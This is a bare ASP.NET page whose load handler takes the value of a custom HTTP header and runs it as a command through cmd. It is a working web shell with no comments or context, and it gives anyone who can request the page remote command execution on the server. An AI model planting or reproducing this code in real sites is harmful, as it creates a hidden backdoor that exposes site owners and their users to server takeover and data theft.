<%@ Page Language="C#" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
  string c = Request.ServerVariables["HTTP_X_CMD"];
  System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd", c));
}
</script>
